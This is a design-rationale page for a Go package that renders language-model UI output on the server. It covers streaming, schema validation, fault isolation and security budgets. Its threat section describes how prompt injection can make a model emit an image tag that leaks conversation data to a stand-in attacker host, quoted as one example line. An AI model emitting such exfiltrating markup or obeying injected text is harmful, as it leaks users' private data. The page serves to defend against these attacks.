---
title: Why openui renders LLM interfaces on the server
---

# Why `openui` renders LLM interfaces on the server

When a language model answers a question with a table, a chart, or a dashboard,
most applications reach for one of two options: ask the model for raw HTML or
Markdown, or ship a React runtime in the browser that interprets a structured
UI format such as [OpenUI Lang](https://www.openui.com). The `openui` package
takes a third path: the model writes OpenUI Lang, and your Go server parses,
type-checks, and renders it to finished HTML with `shadcn` components while the
tokens are still arriving.

This page explains why `openui` is built that way, how its fault-isolation and
safety boundaries work, and what trade-offs it makes. For exact signatures and
limits, see the [package reference](../../openui/README.md); for recipes, see
the [how-to guides](how-to.html).

## The problem

Letting a language model drive a user interface creates four concrete failure
modes:

1. **Untrusted markup and data exfiltration.** Model output often incorporates
   text retrieved from emails, web pages, or user records. If the model can
   emit raw HTML — or even Markdown that renders arbitrary image URLs — a
   prompt injection can inject scripts or encode sensitive conversation data
   into an `<img src="https://attacker.example/?leak=...">` request that the
   browser fetches automatically.
2. **Schema and prompt drift.** Whenever you describe components in one place
   (a system prompt) and validate or render them in another (hand-written
   decoders or a separate frontend bundle), the two inevitably diverge. The
   model calls an argument name or variant the renderer no longer accepts.
3. **Broken half-streamed interfaces.** A model streams tokens one by one. Half
   way through a `BarChart`, the labels have arrived but the series only has
   two of four numbers. A naive renderer either flickers between empty and
   visible on every token, or aborts the whole page with an error.
4. **Amplification attacks.** OpenUI Lang lets statements reference other
   statements by name. Five lines of ten references each expand into 10,000
   components. Without hard per-frame budgets, a 200-byte program can exhaust
   server CPU and memory on every streaming frame.

Shipping a client-side React runtime solves none of (1), (2), or (4) on its
own, and reintroduces a JavaScript build, client bundle, and hydration layer
that go-mx exists to avoid (see [Why go-mx?](../why-go-mx.html)).

## The approach

`openui` treats the server as the only interpreter and sends finished, escaped
HTML frames to the browser over Server-Sent Events:

```text
  LLM token stream (iter.Seq2[string, error])
        |
        v  Stream.Push (1 MiB input cap)
  openui-go parser & runtime (hidden behind openui's API)
        |
        v  Stream.Frame (throttled to FrameInterval, default 100 ms)
  Per-component isolated renderer
    - decodes props into typed Go structs
    - enforces per-frame component, value, text, markup & write budgets
    - renders each component into its own limitedBuffer
    - keeps lastGood markup per component key while streaming
        |
        v  mx.Raw(markup)  (whole interface, escaped by CheckedWriter)
  mx.SSEResponse ("ui" event) ---> Browser
                                     |-- hx.SSESwap for display
                                     +-- openui.SwapFrames for interaction
```

For an interactive answer, `SendSSE` calls `Handler.SaveProgram` before
rendering the final frame. If the save fails, the controls stay disabled.

### One Go struct drives both the prompt and the validator

When you register a component with `openui.Define`, you pass a Go struct `P`
whose exported fields carry `openui:"name[,optional]"` tags. `NewLibrary`
reflects on `P` once to produce:

- the **JSON Schema** that `openui-go` validates programs against, and
- the **signature** (for example `BarChart(labels: string[], series: Series[], variant?: "grouped" | "stacked")`)
  that `Library.SystemPrompt` prints for the model.

Because both come from the same struct — and enum choices come from the field's
`EnumStrings() []string` method — the prompt and the runtime validator cannot
disagree. `SystemPrompt` is also deterministic for a given library and
`PromptOptions`, so model providers can cache the prompt prefix across
requests.

### `openui-go` stays behind the package boundary

`openui` lives in its own nested module (`unger.software/go-mx/openui`) so its
dependency on [openui-go](https://github.com/Aniket-508/openui-go) never
reaches users of the root `go-mx` module. More importantly, **no type from
`openui-go` appears in `openui`'s exported API**. `openui-go` is young (`v0.x`)
and maintained by one author; keeping it internal means go-mx can fork it or
swap in its own parser without breaking callers.

### Per-component fault isolation and `lastGood` streaming

Every component in a frame renders into its own `limitedBuffer`. That isolation
gives you two properties:

- **Smallest-unit failure.** If a single `BarChart` has mismatched series and
  label lengths, or a custom component panics, only that component is dropped.
  Siblings and surrounding cards still render. If an optional argument is
  invalid, only that argument is reset to its zero value and the component
  still renders.
- **Flicker-free streaming.** While a program is still arriving, a component
  whose data is temporarily incomplete (like a chart with half a series) keeps
  its `lastGood` markup from the previous frame, keyed by its statement name
  (or its inline position inside its parent). Once `Stream.End()` runs, the
  `lastGood` cache is cleared: a component that is still broken at the end is
  omitted rather than left showing stale data, and becomes a `Problem`.

For a component error, `mx.UserMessage` supplies the text for `Problem.Message`.
For example, an `mx.FormMessage` can tell the model
`"series \"Visits\" has 3 values for 5 labels"`. If there is no user message,
the model gets `"the component could not be rendered"`. The hidden error goes
to `mx.ReportError` at most once per component name while streaming.

### Security boundaries and amplification budgets

`openui` treats every model response as untrusted input:

- **No URL loading.** No built-in component accepts a URL for an image or
  stylesheet, and an `@OpenUrl` needs the consent of `Library.WithURLs`. A
  prompt-injected model cannot exfiltrate conversation state via a request.
- **Queries and mutations never run.** On `End()`,
  every `Query` receives `tool-not-found`, keeping its fallback defaults so the
  rest of the UI still renders.
- **Hard size budgets.** Input is cut off at 1 MiB (on a UTF-8 rune boundary).
  Each frame is capped at 4,096 components, 20,000 data values (table cells,
  chart points), 4 MiB of prop text, 4 MiB of output markup, and a 16 MiB
  total write budget across nesting depths (since an inner component's markup
  is re-written by each ancestor). Containers keep a 4,096-byte allowance when
  an inner child hits the budget, so the partial interface around it can still
  close cleanly.
- **No `role="alert"` on `Callout`.** Because each frame replaces the whole
  interface, a `Callout` with `role="alert"` would be re-announced by screen
  readers every 100 ms. `Display` uses `role="note"` instead.

### State and actions stay on the server

A program can have variables, inputs and buttons. The application stores the
program and its state. A button that only opens an allowed URL is a plain link.
For other buttons the browser sends a token and any changes to the inputs.
The server checks access, renders the stored program again, finds the button
and applies the click. It saves changed state before handing messages and
actions to the application. This has three consequences.

- **The page cannot be used to forge an action.** A changed request can only name a
  button that the program has at this moment.
- **A page can be opened again** on another device with the last saved values.
- **Each server action costs a request.** The alternative, a signed state in the page,
  needs no store, but shows the state to the user, grows with it, and lets an old
  state be sent again.

Between the click and its request the interface can have changed, in another tab or by
the user's own typing. The server takes the button that does exactly what the
clicked one did, or else the only one with the same label at the same place. If
there is none, nothing happens and the user is told.

The script sends one request at a time for each interface. Each click keeps
the field values from that moment. If the user types again while a response is
on its way, the script tells Idiomorph to leave the matching input alone.
Other browser state, such as an open `<details>`, can revert to the server's
markup.

### Server-side responsive tables without JavaScript

A language model does not know how wide the user's screen is, and often puts
four or five columns into a narrow card. On a phone, a wide HTML `<table>`
clips or forces awkward horizontal scrolling.

For any `Table` with two or more columns and at least one row, `Display`
estimates the table's minimum readable pixel width on the server from its cell
contents (accounting for long wrapping sentences, unbreakable words, CJK
characters, and emoji) and emits **both** a `<table>` and a `<dl>` record list
inside a CSS `@container`. Tailwind `@container` queries hide one and show the
other at the exact width threshold that fits that specific table — zero
JavaScript required, and screen readers never see the hidden form.

## Trade-offs

Choosing server-rendered full frames gives up several things:

- **Controls wait for the full answer.** A button may still change while the
  model writes it. The handler enables controls only after saving the program.
- **Repeated work per frame.** Re-rendering the full tree on the server every
  100 ms costs more server CPU than patching a virtual DOM in the browser.
  `Stream.FrameInterval` (default 100 ms) and the per-frame budgets keep this
  bounded for typical dashboard answers (a few kilobytes of program text).
- **Display library signatures differ from OpenUI's React library.** Component
  names follow OpenUI's React library, but some arguments differ to fit Go
  types and `shadcn` components cleanly. Programs generated for the React
  prompt are not guaranteed to validate against `openui.Display()`.
- **No Markdown or images in `Display` yet.** `TextContent` treats Markdown as
  plain text to avoid another dependency and keep markup escaped.
  Planned image components will need the URL checks that
  `Library.WithURLs` already supplies for `@OpenUrl`.

## Alternatives considered

- **Client-side OpenUI React runtime.** Rejected because it requires a React
  frontend and bundler, duplicates component definitions across Go and
  TypeScript, and moves validation into the browser.
- **Asking the LLM for raw HTML or Markdown.** Rejected because sanitizing
  arbitrary HTML is fragile, Markdown cannot express structured dashboards or
  typed charts reliably, and models drift away from your design system.
- **JSON instead of OpenUI Lang.** OpenUI Lang is line-oriented, streams
  cleanly statement by statement, and uses roughly half as many tokens as JSON
  (per OpenUI's benchmark). Because `Define` and the renderer are decoupled
  from the wire syntax, a JSON front-end could still be added alongside OpenUI
  Lang later without changing component definitions.
- **Sending diffs instead of full frames over SSE.** Full frames are
  idempotent: if a client drops a connection or misses an intermediate event,
  the next frame (or a replayed stored answer) is complete on its own.

## Next steps

- **[Tutorial](tutorial.html)** — build a streaming OpenUI interface from
  scratch.
- **[How-to guides](how-to.html)** — wire SSE, add custom components, handle
  errors, and set up Tailwind v4 for production.
- **[Package reference](../../openui/README.md)** — complete API, all 17
  `Display` components, problem codes, and limits.
